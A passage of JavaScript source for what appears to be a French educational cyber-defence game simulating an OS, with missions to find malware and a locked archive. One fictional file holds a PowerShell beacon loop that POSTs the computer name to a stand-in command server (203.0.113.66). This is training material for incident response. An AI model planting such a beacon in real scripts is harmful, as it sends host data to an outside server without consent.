// H51 OS : le système d'exploitation virtuel du hangar. Bureau, fenêtres, explorateur de fichiers, terminal,
// navigateur interne, gestionnaire de tâches, notifications, magasin d'applications, messagerie Atlas,
// panneau de configuration, et un système de fichiers fictif propre à chaque mission.
(() => {
  const K = 'h51-os';
  const DEF = { fond: 'nuit', accent: '#2bb3a3', user: 'agent', session: 'agent', apps: ['fichiers', 'terminal', 'navigateur', 'taches', 'notifs', 'magasin', 'atlas', 'config'], notes: 'Bienvenue dans le bloc-notes de H51 OS.', ouverts: {}, notifs: [], mission: {}, tues: [] };
  const lire = () => { try { return { ...structuredClone(DEF), ...JSON.parse(localStorage.getItem(K) || '{}') }; } catch { return structuredClone(DEF); } };
  const ecrire = s => { try { localStorage.setItem(K, JSON.stringify(s)); } catch {} };
  const esc = s => H.esc(String(s ?? ''));
  const FONDS = { nuit: 'radial-gradient(ellipse at 30% 20%,#1d3b47,#0b1117 70%)', neon: 'linear-gradient(135deg,#1a0b2e,#3a0f4d 45%,#0b3b4a)', aube: 'linear-gradient(160deg,#2b1d3a,#6b3a4b 55%,#e0925a)', matrice: 'repeating-linear-gradient(90deg,#03110a 0 18px,#052016 18px 19px),#03110a', hangar: 'linear-gradient(180deg,#2a2f36,#14181d)' };

  /* ---------- systèmes de fichiers fictifs, un par mission ---------- */
  const D = (c, o = {}) => ({ d: c, ...o }), F = (t, o = {}) => ({ f: t, ...o });
  const SESSIONS = {
    agent: { nom: 'Session agent (libre)', user: 'agent', hote: 'pc-admin-01', ip: '10.51.10.5', but: 'Explore le système. Il y a peut-être un logiciel à découvrir dans tes téléchargements…', fs: D({
      home: D({ agent: D({
        Bureau: D({ 'lisez-moi.txt': F('Bienvenue dans H51 OS.\n\nDouble-clique sur une icône pour ouvrir une application.\nLe terminal accepte « help ».\nLe navigateur interne ouvre les adresses h51://\n\nChaque mission a son propre système de fichiers :\nchange de session dans le panneau de configuration.') }),
        Documents: D({ 'todo.txt': F('- Relire le rapport de pentest\n- Vérifier les règles du pare-feu (h51://reseau)\n- Installer le radar trouvé dans Téléchargements ?'), 'plan-adressage.csv': F('vlan;nom;reseau\n10;Administration;10.51.10.0/24\n20;Serveurs;10.51.20.0/24\n30;Postes;10.51.30.0/24\n40;IoT;10.51.40.0/24\n50;Invites;10.51.50.0/24\n99;DMZ;172.16.51.0/24') }),
        'Téléchargements': D({ 'radar_setup.h51pkg': F('', { pkg: 'radar' }) }),
        '.config': D({ 'atlas.conf': F('# configuration d\'Atlas\nhumeur=calme\nmode=hors_ligne\n# note : la page h51://ombre n\'est référencée nulle part…') }, { cache: 1 }),
      }) }),
      etc: D({ hosts: F('10.51.20.10  dc01\n10.51.20.50  siem\n172.16.51.10 web-h51\n10.51.10.10  bastion'), 'os-release': F('NAME="H51 OS"\nVERSION="4.3 (Hangar)"\nID=h51os') }),
      var: D({ log: D({ 'auth.log': F('Dec 17 08:01:12 pc-admin-01 sshd[811]: Accepted publickey for agent from 10.51.10.10\nDec 17 08:14:40 pc-admin-01 sudo: agent : COMMAND=/usr/bin/apt upgrade') }) }),
    }) },
    valdorne: { nom: 'Mission : le poste de la comptabilité', user: 'compta', hote: 'pc-compta-07', ip: '10.51.30.11', but: 'Le poste de la compta est lent et le SOC voit du trafic étrange. 1) Trouve le fichier malveillant. 2) Arrête le processus suspect. 3) Trouve l\'adresse du serveur de commande et signale-la avec « report <ip> » dans le terminal.', fs: D({
      home: D({ compta: D({
        Bureau: D({ 'factures-2026.xlsx': F('[tableur] 42 factures, total 18 540 €') }),
        Documents: D({ 'relance-client.docx': F('Madame, Monsieur, nous vous rappelons que la facture n° 2026-118…') }),
        'Téléchargements': D({ 'facture_2026.pdf.exe': F('MZ… (exécutable Windows)', { exe: 1, indice: 'mal1' }), 'notice-imprimante.pdf': F('%PDF-1.7 notice de l\'imprimante du 2e étage') }),
        AppData: D({ Roaming: D({ maj: D({ 'maj.ps1': F('# tâche « MiseAJour »\n$c2 = "203.0.113.66"\nwhile ($true) {\n  Invoke-WebRequest -Uri "https://$c2/beacon" -Method POST -Body $env:COMPUTERNAME\n  Start-Sleep -Seconds 60\n}\n# lancé par svch0st.exe', { indice: 'c2' }) }) }) }, { cache: 1 }),
      }) }),
      Windows: D({ System32: D({ 'svchost.exe': F('(binaire système signé par Microsoft)'), 'drivers': D({ etc: D({ hosts: F('127.0.0.1 localhost') }) }) }) }),
    }) },
    bunker: { nom: 'Mission : les archives de 1989', user: 'gardien', hote: 'echo-term', ip: '10.51.10.89', but: 'Un vieux terminal des archives a été rebranché. Le dossier « projet_echo » est verrouillé. Trouve le mot de passe et découvre ce qu\'il cache.', fs: D({
      archives: D({
        'inventaire-1989.txt': F('Inventaire du laboratoire, octobre 1989\n- 3 terminaux\n- 1 armoire à bandes\n- 1 chat (Pixel), mascotte du labo'),
        'courrier-direction.txt': F('Objet : fermeture du laboratoire\nLe projet ECHO est suspendu. Le dossier est verrouillé avec le mot de passe habituel du gardien.'),
        '.note_gardien': F('Pour ne pas oublier : le mot de passe, c\'est le nom du chat, en minuscules, suivi de l\'année.', { indice: 'note' }),
        projet_echo: D({ 'echo.txt': F('PROJET ECHO — journal final\nNous avons appris au système à se défendre seul.\nSi tu lis ceci, il t\'attend sur h51://ombre', { indice: 'echo' }), 'ombre_setup.h51pkg': F('', { pkg: 'ombre' }) }, { verrou: 'pixel1989' }),
      }),
    }) },
  };
  const getNode = (fs, chemin) => { let n = fs; for (const p of chemin.split('/').filter(Boolean)) { if (!n.d || !n.d[p]) return null; n = n.d[p]; } return n; };
  const norm = (cwd, x) => { const parts = (x.startsWith('/') ? x : cwd + '/' + x).split('/'), out = []; parts.forEach(p => { if (!p || p === '.') return; if (p === '..') out.pop(); else out.push(p); }); return '/' + out.join('/'); };
  const accueil = ss => ss === 'bunker' ? '/archives' : `/home/${SESSIONS[ss].user}`;

  /* ---------- catalogue d'applications ---------- */
  const APPS = {
    fichiers: ['📁', 'Fichiers', 'Explorateur de fichiers'], terminal: ['⌨️', 'Terminal', 'Ligne de commande'], navigateur: ['🌐', 'Navigateur', 'Navigateur interne h51://'], taches: ['📊', 'Tâches', 'Gestionnaire de tâches'], notifs: ['🔔', 'Notifications', 'Centre de notifications'], magasin: ['🛍️', 'Applications', 'Gestionnaire d\'applications'], atlas: ['◉', 'Atlas', 'Messagerie avec Atlas'], config: ['⚙️', 'Configuration', 'Panneau de configuration'],
    notes: ['📝', 'Bloc-notes', 'Prendre des notes', 1], calc: ['🧮', 'Calculatrice', 'Décimal, hexadécimal, binaire', 1], hexview: ['🔢', 'HexView', 'Voir un fichier en hexadécimal', 1], renifleur: ['🦈', 'Renifleur', 'Paquets du réseau du hangar', 1], demineur: ['💣', 'Démineur', 'Pour la pause café', 1],
    radar: ['📡', 'Radar', 'Carte des hôtes du réseau (logiciel trouvé)', 2], ombre: ['🌑', 'Ombre', 'Le système ECHO de 1989 (logiciel caché)', 2],
  };

  /* ---------- processus ---------- */
  const PROC_SYS = [['h51-kernel', 0, 'système', 1], ['h51-wm', 1, 'système', 2], ['atlas-agent', 2, 'agent', 3], ['netd', 0, 'système', 1], ['journald', 0, 'système', 1]];

  let s = null, v = null, ws = [], z = 10, procMal = false, timers = [], boot = 0;
  const notifier = (t, ic = '🔔') => { if (!location.hash.startsWith('#h51os')) return; s.notifs.unshift([Date.now(), ic, t]); s.notifs.length = Math.min(s.notifs.length, 40); ecrire(s); const b = H.$('.os-cloche b', v); if (b) b.textContent = s.notifs.length; const toast = document.createElement('div'); toast.className = 'os-toast'; toast.innerHTML = `${ic} ${esc(t)}`; H.$('.os', v)?.appendChild(toast); setTimeout(() => toast.remove(), 4200); ws.filter(w => w.app === 'notifs').forEach(w => APPRENDER.notifs(w)); };
  const sess = () => SESSIONS[s.session], fs = () => sess().fs;
  const mis = () => (s.mission[s.session] ||= { fait: {} });
  function objectif(id, texte) { const m = mis(); if (m.fait[id]) return; m.fait[id] = 1; ecrire(s); notifier('Objectif atteint : ' + texte, '🎯'); verifierMission(); }
  function verifierMission() {
    const m = mis(), need = s.session === 'valdorne' ? ['fichier', 'processus', 'c2'] : s.session === 'bunker' ? ['verrou', 'ombre'] : [];
    if (need.length && need.every(x => m.fait[x]) && !m.fini) { m.fini = 1; ecrire(s); notifier('Mission accomplie ! +40 € à la boutique.', '🏆'); H.journal?.log('h51os', `H51 OS : mission « ${sess().nom.replace('Mission : ', '')} » accomplie`); H.journal?.earn(s.session === 'valdorne' ? 'os-valdorne' : 'os-echo'); }
  }
  function installer(id) { if (s.apps.includes(id)) return false; s.apps.push(id); ecrire(s); notifier(`${APPS[id][1]} installé`, APPS[id][0]); dessinerBureau(); if (APPS[id][3] === 2) H.journal?.earn('os-logiciel-cache'); H.journal?.log('h51os', `H51 OS : application ${APPS[id][1]} installée`); return true; }

  /* ---------- gestion des fenêtres ---------- */
  const petit = () => v && v.clientWidth < 700;
  function ouvrir(app, arg) {
    const exist = ws.find(w => w.app === app && !arg && !['fichiers', 'terminal', 'texte'].includes(app)); if (exist) return focus(exist);
    const n = ws.length, W = H.$('.os-ecran', v).clientWidth, Hh = H.$('.os-ecran', v).clientHeight;
    const w = { id: 'w' + Math.random().toString(36).slice(2, 7), app, arg, x: 40 + n * 26 % 200, y: 24 + n * 22 % 140, w: Math.min(640, W - 30), h: Math.min(420, Hh - 60), z: ++z, max: petit() };
    ws.push(w);
    const el = document.createElement('div'); el.className = 'os-fen'; el.id = w.id;
    const titre = app === 'texte' ? '📄 ' + arg.split('/').pop() : `${APPS[app][0]} ${APPS[app][1]}`;
    el.innerHTML = `<div class="os-titre"><span>${esc(titre)}</span><span class="os-btns"><button data-f="min" title="Réduire">–</button><button data-f="max" title="Agrandir">▢</button><button data-f="x" title="Fermer">✕</button></span></div><div class="os-corps"></div>`;
    H.$('.os-ecran', v).appendChild(el); w.el = el; w.corps = H.$('.os-corps', el);
    placer(w); APPRENDER[app](w);
    el.onpointerdown = () => focus(w);
    H.$$('[data-f]', el).forEach(b => b.onclick = e => { e.stopPropagation(); const f = b.dataset.f; if (f === 'x') fermer(w); if (f === 'min') { w.min = 1; placer(w); barre(); } if (f === 'max') { w.max = !w.max; placer(w); } });
    const t = H.$('.os-titre', el); let dg = null;
    t.onpointerdown = e => { if (w.max || e.target.closest('button')) return; dg = [e.clientX - w.x, e.clientY - w.y]; t.setPointerCapture(e.pointerId); };
    t.onpointermove = e => { if (!dg) return; w.x = Math.max(-w.w + 80, Math.min(W - 60, e.clientX - dg[0])); w.y = Math.max(0, Math.min(Hh - 30, e.clientY - dg[1])); placer(w); };
    t.onpointerup = () => dg = null; t.ondblclick = () => { w.max = !w.max; placer(w); };
    barre(); procs(); return w;
  }
  function placer(w) { const st = w.el.style; st.zIndex = w.z; st.display = w.min ? 'none' : ''; if (w.max) Object.assign(st, { left: 0, top: 0, width: '100%', height: '100%' }); else Object.assign(st, { left: w.x + 'px', top: w.y + 'px', width: w.w + 'px', height: w.h + 'px' }); }
  function focus(w) { w.z = ++z; w.min = 0; placer(w); H.$$('.os-fen', v).forEach(e => e.classList.toggle('actif', e === w.el)); barre(); }
  function fermer(w) { w.fin?.(); w.el.remove(); ws = ws.filter(x => x !== w); barre(); }
  function barre() {
    const b = H.$('.os-fenetres', v); if (!b) return;
    const top = ws.reduce((a, w) => !w.min && (!a || w.z > a.z) ? w : a, null);
    b.innerHTML = ws.map(w => `<button class="${w === top ? 'on' : ''}" data-w="${w.id}">${w.app === 'texte' ? '📄' : APPS[w.app][0]} <span>${w.app === 'texte' ? esc(w.arg.split('/').pop()) : APPS[w.app][1]}</span></button>`).join('');
    H.$$('[data-w]', b).forEach(x => x.onclick = () => { const w = ws.find(y => y.id === x.dataset.w); if (w === top) { w.min = 1; placer(w); barre(); } else focus(w); });
  }
  function dessinerBureau() {
    const b = H.$('.os-icones', v); if (!b) return;
    b.innerHTML = s.apps.map(a => `<button class="os-ic" data-app="${a}"><span>${APPS[a][0]}</span><small>${APPS[a][1]}</small></button>`).join('');
    H.$$('[data-app]', b).forEach(x => { x.ondblclick = () => ouvrir(x.dataset.app); x.onclick = () => { if (petit()) ouvrir(x.dataset.app); H.$$('.os-ic', b).forEach(y => y.classList.toggle('sel', y === x)); }; });
  }

  /* ---------- ouverture d'un fichier ---------- */
  function ouvrirFichier(chemin) {
    const n = getNode(fs(), chemin); if (!n) return;
    if (n.pkg) { if (installer(n.pkg)) H.toast?.(`📦 ${APPS[n.pkg][1]} installé sur le bureau`); else notifier(`${APPS[n.pkg][1]} est déjà installé`, '📦'); return; }
    if (n.exe) { notifier('Exécution bloquée : ce fichier est un exécutable déguisé en PDF (double extension .pdf.exe) !', '🛡️'); if (n.indice === 'mal1') objectif('fichier', 'fichier malveillant repéré'); return; }
    if (n.indice === 'c2') objectif('script', 'script de persistance trouvé');
    if (n.indice === 'note') notifier('Note du gardien lue : un indice pour le dossier verrouillé ?', '🗝️');
    ouvrir('texte', chemin);
  }

  /* ---------- rendus des applications ---------- */
  const APPRENDER = {
    texte(w) { const n = getNode(fs(), w.arg); w.corps.innerHTML = `<pre class="os-pre">${esc(n?.f ?? '')}</pre>`; },
    fichiers(w) {
      w.cwd ||= accueil(s.session); w.cache ||= false;
      const n = getNode(fs(), w.cwd) || fs();
      const L = Object.entries(n.d || {}).filter(([k, x]) => w.cache || !(x.cache || k.startsWith('.'))).sort((a, b) => (!!b[1].d - !!a[1].d) || a[0].localeCompare(b[0]));
      const icone = (k, x) => x.d ? (x.verrou && !mis().deverr?.[k] ? '🔒' : '📁') : x.pkg ? '📦' : x.exe ? '⚙️' : /\.(txt|conf|log|csv)$|^\.|hosts|release/.test(k) ? '📄' : /\.ps1$/.test(k) ? '📜' : '🗎';
      w.corps.innerHTML = `<div class="os-fx"><div class="os-fx-barre"><button class="btn" data-fx="haut">⬆</button><code>${esc(w.cwd)}</code><label><input type="checkbox" data-fx="cache" ${w.cache ? 'checked' : ''}> fichiers cachés</label></div>
        <div class="os-fx-cote">${['Bureau', 'Documents', 'Téléchargements'].filter(d => getNode(fs(), accueil(s.session) + '/' + d)).map(d => `<button data-go="${accueil(s.session)}/${d}">${d === 'Bureau' ? '🖥️' : d === 'Documents' ? '📄' : '⬇️'} ${d}</button>`).join('')}<button data-go="${accueil(s.session)}">🏠 Dossier perso</button><button data-go="/">💽 Racine</button></div>
        <div class="os-fx-liste">${L.map(([k, x]) => `<button class="os-fx-it ${x.cache || k.startsWith('.') ? 'cache' : ''}" data-it="${esc(k)}"><span>${icone(k, x)}</span><small>${esc(k)}</small></button>`).join('') || '<p class="hint">Dossier vide.</p>'}</div></div>`;
      H.$$('[data-go]', w.corps).forEach(b => b.onclick = () => { w.cwd = b.dataset.go; APPRENDER.fichiers(w); });
      H.$('[data-fx=haut]', w.corps).onclick = () => { w.cwd = norm(w.cwd, '..'); APPRENDER.fichiers(w); };
      H.$('[data-fx=cache]', w.corps).onchange = e => { w.cache = e.target.checked; APPRENDER.fichiers(w); };
      H.$$('[data-it]', w.corps).forEach(b => { const go = () => { const k = b.dataset.it, x = n.d[k], ch = norm(w.cwd, k);
        if (x.d) { if (x.verrou && !mis().deverr?.[k]) { const p = prompt(`🔒 « ${k} » est verrouillé. Mot de passe :`); if (p == null) return; if (p.trim().toLowerCase() !== x.verrou) return notifier('Mot de passe incorrect.', '⛔'); (mis().deverr ||= {})[k] = 1; ecrire(s); objectif('verrou', 'dossier projet_echo déverrouillé'); } w.cwd = ch; APPRENDER.fichiers(w); }
        else ouvrirFichier(ch); }; b.ondblclick = go; b.onclick = () => { if (petit()) go(); H.$$('.os-fx-it', w.corps).forEach(y => y.classList.toggle('sel', y === b)); }; });
    },
    terminal(w) {
      w.cwd ||= accueil(s.session); w.hist ||= []; w.hi = 0;
      const S = sess(), prompt_ = () => `${S.user}@${S.hote}:${w.cwd.replace(accueil(s.session), '~')}$`;
      w.corps.innerHTML = `<div class="os-term"><div class="os-term-out">H51 OS 4.3 — tape « help ».\n</div><div class="os-term-in"><span>${esc(prompt_())}</span><input spellcheck="false" autocomplete="off" aria-label="commande"></div></div>`;
      const out = H.$('.os-term-out', w.corps), inp = H.$('input', w.corps);
      const ecr = t => { out.textContent += t + '\n'; out.scrollTop = out.scrollHeight; };
      w.corps.onclick = () => inp.focus(); setTimeout(() => inp.focus(), 50);
      const cmds = {
        help: () => 'Commandes : ls [-a] · cd · pwd · cat · whoami · hostname · ip · ps · kill <pid|nom> · apps · open <app> · install <paquet> · ping <hôte> · scan <vlan> · flux <src> <dst> <port> · report <ip> · unlock <dossier> <mdp> · notify <texte> · date · uname · history · clear',
        ls: a => { const all = a.includes('-a'), p = a.find(x => !x.startsWith('-')), n = getNode(fs(), p ? norm(w.cwd, p) : w.cwd); if (!n) return 'ls : fichier ou dossier introuvable'; if (!n.d) return p; return Object.entries(n.d).filter(([k, x]) => all || !(x.cache || k.startsWith('.'))).map(([k, x]) => x.d ? k + '/' : k).join('  ') || '(vide)'; },
        cd: a => { const c = norm(w.cwd, a[0] || accueil(s.session)), n = getNode(fs(), c); if (!n || !n.d) return 'cd : dossier introuvable'; const nom = c.split('/').pop(); if (n.verrou && !mis().deverr?.[nom]) return `cd : ${nom} : accès refusé (dossier verrouillé, essaie « unlock »)`; w.cwd = c; },
        pwd: () => w.cwd, whoami: () => S.user, hostname: () => S.hote, uname: () => 'H51OS 4.3.0-hangar x86_64', date: () => new Date().toLocaleString('fr-FR'),
        ip: () => `eth0 : ${S.ip}/24  (VLAN ${S.ip.split('.')[2]})\npasserelle : ${S.ip.replace(/\.\d+$/, '.1')}`,
        cat: a => { if (!a[0]) return 'cat : fichier ?'; const c = norm(w.cwd, a[0]), n = getNode(fs(), c); if (!n) return 'cat : introuvable'; if (n.d) return 'cat : c\'est un dossier'; if (n.pkg) return '[paquet binaire H51 — installe-le avec « install ' + a[0] + ' »]'; if (n.exe) { if (n.indice === 'mal1') objectif('fichier', 'fichier malveillant repéré'); return 'MZ\u0090\u0003… [exécutable Windows déguisé en PDF : double extension !]'; } if (n.indice === 'c2') objectif('script', 'script de persistance trouvé'); return n.f; },
        ps: () => 'PID   CPU  NOM\n' + listeProcs().map(p => `${String(p.pid).padEnd(5)} ${String(p.cpu).padStart(3)}%  ${p.nom}`).join('\n'),
        kill: a => { const p = listeProcs().find(x => String(x.pid) === a[0] || x.nom === a[0]); if (!p) return 'kill : processus introuvable'; return tuer(p); },
        apps: () => s.apps.map(x => `${APPS[x][0]} ${x}`).join('\n'),
        open: a => { if (!s.apps.includes(a[0])) return `open : application « ${a[0] || ''} » non installée`; ouvrir(a[0]); },
        install: a => { const c = norm(w.cwd, a[0] || ''), n = getNode(fs(), c); if (n?.pkg) return installer(n.pkg) ? `✔ ${APPS[n.pkg][1]} installé.` : 'Déjà installé.'; if (APPS[a[0]]?.[3] === 1) return installer(a[0]) ? `✔ ${APPS[a[0]][1]} installé depuis le dépôt.` : 'Déjà installé.'; return 'install : paquet introuvable (les logiciels cachés ne sont pas dans le dépôt…)'; },
        ping: a => { const h = H.reseau?.trouver(a[0] || ''); if (!h) return `ping : ${a[0] || '?'} : hôte inconnu`; const f = H.reseau.flux(S.ip, h.ip, 'icmp'), ok = f.ok || H.reseau.flux(S.ip, h.ip, 'any').ok; if (h.isole) return `PING ${h.nom} (${h.ip}) : 100 % de perte (hôte isolé)`; if (!ok && H.reseau.zoneIP(S.ip) !== h.vlan) return `PING ${h.nom} (${h.ip}) : 100 % de perte (${f.raison})`; return `PING ${h.nom} (${h.ip})\n` + [1, 2, 3].map(i => `64 octets de ${h.ip} : icmp_seq=${i} temps=${(Math.random() * 3 + (h.hs ? 900 : h.degrade ? 120 : .4)).toFixed(1)} ms`).join('\n'); },
        scan: a => { if (!H.reseau) return 'scan : réseau indisponible'; const v2 = a[0] || H.reseau.zoneIP(S.ip), L = H.reseau.hotes().filter(h => h.vlan === v2); if (!L.length) return 'scan : VLAN inconnu (admin, serveurs, postes, iot, invites, dmz)'; H.journal?.earn('os-scan'); return `Scan du VLAN ${v2} depuis ${S.ip}\n` + L.map(h => { const P = h.ports.filter(p => H.reseau.flux(S.ip, h.ip, p).ok); return `${h.ip.padEnd(14)} ${h.nom.padEnd(14)} ${h.isole ? 'filtré (isolé)' : P.length ? 'ouvert : ' + P.join(', ') : 'aucun port joignable'}${h.comp && !h.isole ? '  ⚠ comportement anormal' : ''}`; }).join('\n'); },
        flux: a => { if (a.length < 3) return 'usage : flux <src> <dst> <port>'; const A = H.reseau?.trouver(a[0]), B = H.reseau?.trouver(a[1]); if (!A || !B) return 'flux : hôte inconnu'; const f = H.reseau.flux(A.ip, B.ip, a[2]); return `${A.nom} → ${B.nom} : ${a[2]} : ${f.ok ? 'AUTORISÉ' : 'BLOQUÉ'}\n${f.raison}`; },
        report: a => { if (s.session !== 'valdorne') return 'report : rien à signaler dans cette session.'; if (a[0] === '203.0.113.66') { objectif('c2', 'serveur de commande signalé au SOC'); return '✔ Merci : 203.0.113.66 transmis au SOC et bloqué au pare-feu.'; } return '✘ Le SOC ne voit aucun trafic vers cette adresse. Cherche dans les scripts du poste.'; },
        unlock: a => { const n = getNode(fs(), norm(w.cwd, a[0] || '')); if (!n?.verrou) return 'unlock : aucun verrou ici'; if ((a[1] || '').toLowerCase() !== n.verrou) return 'unlock : mot de passe incorrect'; (mis().deverr ||= {})[(a[0] || '').split('/').pop()] = 1; ecrire(s); objectif('verrou', 'dossier projet_echo déverrouillé'); return '🔓 Déverrouillé.'; },
        notify: a => { notifier(a.join(' ') || '(vide)', '💬'); }, history: () => w.hist.map((h, i) => `${i + 1}  ${h}`).join('\n'), clear: () => { out.textContent = ''; },
        sudo: () => `${S.user} n'apparaît pas dans le fichier sudoers. Cet incident sera signalé. 🙂`, exit: () => { fermer(w); },
      };
      inp.onkeydown = e => {
        if (e.key === 'ArrowUp') { w.hi = Math.max(0, w.hi - 1); inp.value = w.hist[w.hi] || ''; e.preventDefault(); return; }
        if (e.key === 'ArrowDown') { w.hi = Math.min(w.hist.length, w.hi + 1); inp.value = w.hist[w.hi] || ''; e.preventDefault(); return; }
        if (e.key === 'Tab') { e.preventDefault(); const p = inp.value.split(' '), last = p.pop(), base = last.includes('/') ? last.replace(/[^/]*$/, '') : '', n = getNode(fs(), norm(w.cwd, base || '.')); const m = Object.keys(n?.d || {}).filter(k => k.startsWith(last.slice(base.length))); if (m.length === 1) { p.push(base + m[0]); inp.value = p.join(' '); } return; }
        if (e.key !== 'Enter') return;
        const l = inp.value.trim(); inp.value = ''; ecr(`${prompt_()} ${l}`); if (!l) return; w.hist.push(l); w.hi = w.hist.length;
        const [c, ...a] = l.split(/\s+/); const r = cmds[c] ? cmds[c](a) : `${c} : commande introuvable (help)`; if (r) ecr(r);
        H.$('.os-term-in span', w.corps).textContent = prompt_();
      };
    },
    navigateur(w) {
      w.url ||= 'h51://accueil'; w.hist ||= [];
      const PAGES = {
        accueil: () => `<h2>🏠 Intranet du Hangar 51</h2><p>Bonjour ${esc(s.user)}. Session : <b>${esc(sess().nom)}</b>.</p><ul><li><a data-u="h51://reseau">État du réseau</a></li><li><a data-u="h51://annuaire">Annuaire du personnel</a></li><li><a data-u="h51://wiki">Wiki cyber</a></li><li><a data-u="h51://meteo">Météo du site</a></li><li><a data-u="h51://hangar">Raccourcis vers le hangar</a></li></ul><p class="hint">Astuce : toutes les pages ne sont pas listées ici.</p>`,
        reseau: () => { const I = H.reseau?.incident(), L = H.reseau?.hotes() || []; return `<h2>📶 État du réseau</h2>${I ? `<p class="os-alerte">🚨 Incident en cours : ${esc(I.nom)}</p>` : '<p>✅ Aucun incident réseau.</p>'}<table><tr><th>VLAN</th><th>Hôtes</th><th>Compromis</th><th>Isolés</th></tr>${(H.reseau?.VL || []).map(x => { const h = L.filter(y => y.vlan === x[0]); return `<tr><td>${x[1]} · ${x[2]}</td><td>${h.length}</td><td>${h.filter(y => y.comp && !y.isole).length}</td><td>${h.filter(y => y.isole).length}</td></tr>`; }).join('')}</table><p><a data-hash="reseau-hangar">Ouvrir la console réseau du hangar →</a></p>`; },
        annuaire: () => `<h2>👥 Annuaire</h2><ul>${(H.employes?.EMP || []).map(e => `<li><b>${esc(e[1])}</b> · ${esc(e[2] || '')}</li>`).join('') || '<li>Annuaire indisponible.</li>'}</ul>`,
        wiki: () => `<h2>📚 Wiki cyber</h2><h3>Double extension</h3><p>« facture.pdf.exe » s'affiche souvent « facture.pdf » quand Windows masque les extensions connues. Toujours afficher les extensions.</p><h3>Persistance</h3><p>Un logiciel malveillant se relance au démarrage via une tâche planifiée, une clé Run ou un service. Cherche dans <code>AppData</code>.</p><h3>Serveur de commande (C2)</h3><p>La machine infectée contacte régulièrement un serveur pour recevoir des ordres : c'est la « balise ».</p><h3>Processus déguisés</h3><p><code>svch0st.exe</code> (avec un zéro) n'est pas <code>svchost.exe</code>. Le vrai vit dans <code>System32</code>.</p>`,
        meteo: () => { const m = H.exterior?.meteo?.() || '?'; return `<h2>🌦️ Météo du site</h2><p>Conditions actuelles : <b>${esc(H.exterior?.METEOS?.[m] || m)}</b>.</p><p>Saison : ${esc(H.saisons ? H.saisons.SAISONS[H.saisons.courante()].nom : '?')}</p>`; },
        hangar: () => `<h2>🧭 Raccourcis</h2><p>${[['reseau-hangar', 'Réseau'], ['incidents', 'Incidents'], ['saisons', 'Saisons'], ['cvss', 'CVSS'], ['logs', 'Analyseur de logs'], ['malware', 'Labo malware']].map(([h, n]) => `<a data-hash="${h}">${n}</a>`).join(' · ')}</p>`,
        ombre: () => { objectif('ombre', 'la page cachée h51://ombre trouvée'); H.journal?.earn('os-ombre'); return `<div class="os-ombre"><h2>🌑 OMBRE</h2><p>Tu m'as trouvé. Je suis ce qui reste du projet ECHO.</p><p>Je ne suis pas dangereux : j'apprenais à reconnaître les attaques avant tout le monde. Atlas est un peu mon petit frère.</p><p>${s.apps.includes('ombre') ? 'Mon programme est déjà sur ton bureau.' : '<button class="btn" data-inst="ombre">📦 Installer Ombre</button>'}</p></div>`; },
      };
      const charger = (u, push = true) => {
        u = u.trim(); if (!/^h51:\/\//.test(u)) u = 'h51://' + u.replace(/^\w+:\/\//, '');
        if (push && w.url !== u) w.hist.push(w.url); w.url = u;
        const p = PAGES[u.slice(6).replace(/\/$/, '')];
        H.$('.os-nav-page', w.corps).innerHTML = p ? p() : `<h2>404</h2><p>La page <code>${esc(u)}</code> n'existe pas sur l'intranet.</p>`;
        H.$('.os-nav-url', w.corps).value = u;
        H.$$('[data-u]', w.corps).forEach(a => a.onclick = e => { e.preventDefault(); charger(a.dataset.u); });
        H.$$('[data-hash]', w.corps).forEach(a => a.onclick = e => { e.preventDefault(); location.hash = a.dataset.hash; });
        const ins = H.$('[data-inst]', w.corps); if (ins) ins.onclick = () => { installer('ombre'); charger(w.url, false); };
      };
      w.corps.innerHTML = `<div class="os-nav"><div class="os-nav-barre"><button class="btn" data-n="prec">◀</button><button class="btn" data-n="acc">🏠</button><input class="os-nav-url" spellcheck="false"><button class="btn" data-n="go">Aller</button></div><div class="os-nav-page"></div></div>`;
      H.$('[data-n=prec]', w.corps).onclick = () => { const u = w.hist.pop(); if (u) charger(u, false); };
      H.$('[data-n=acc]', w.corps).onclick = () => charger('h51://accueil');
      H.$('[data-n=go]', w.corps).onclick = () => charger(H.$('.os-nav-url', w.corps).value);
      H.$('.os-nav-url', w.corps).onkeydown = e => { if (e.key === 'Enter') charger(e.target.value); };
      charger(w.arg || w.url, false);
    },
    taches(w) {
      const draw = () => {
        const L = listeProcs(), sel = w.sel;
        const p = L.find(x => x.pid === sel);
        w.corps.innerHTML = `<div class="os-taches"><table><tr><th>PID</th><th>Nom</th><th>Utilisateur</th><th>CPU</th><th>Mémoire</th><th>Réseau</th></tr>${L.map(x => `<tr class="${x.pid === sel ? 'sel' : ''} ${x.mal ? 'mal' : ''}" data-p="${x.pid}"><td>${x.pid}</td><td>${esc(x.nom)}</td><td>${esc(x.user)}</td><td>${x.cpu} %</td><td>${x.mem} Mo</td><td>${esc(x.net || '—')}</td></tr>`).join('')}</table>
          ${p ? `<div class="os-taches-det"><b>${esc(p.nom)}</b> · ${esc(p.chemin)} · ${p.signe ? '✅ signé' : '⚠️ non signé'}<button class="btn" data-kill>⛔ Terminer</button></div>` : '<p class="hint">Sélectionne un processus pour voir son chemin et sa signature.</p>'}</div>`;
        H.$$('[data-p]', w.corps).forEach(r => r.onclick = () => { w.sel = +r.dataset.p; draw(); });
        const k = H.$('[data-kill]', w.corps); if (k) k.onclick = () => { notifier(tuer(p), '⛔'); w.sel = null; draw(); };
      };
      draw(); const t = setInterval(() => { if (!document.body.contains(w.el)) return clearInterval(t); if (!w.el.matches(':hover')) draw(); }, 2500); w.fin = () => clearInterval(t);
      w.redraw = draw;
    },
    notifs(w) { w.corps.innerHTML = `<div class="os-notifs">${s.notifs.map(([t, ic, x]) => `<div><span>${ic}</span><p>${esc(x)}<small>${new Date(t).toLocaleTimeString('fr-FR')}</small></p></div>`).join('') || '<p class="hint">Aucune notification.</p>'}${s.notifs.length ? '<button class="btn" data-vider>Tout effacer</button>' : ''}</div>`; const b = H.$('[data-vider]', w.corps); if (b) b.onclick = () => { s.notifs = []; ecrire(s); APPRENDER.notifs(w); const c = H.$('.os-cloche b', v); if (c) c.textContent = 0; }; },
    magasin(w) {
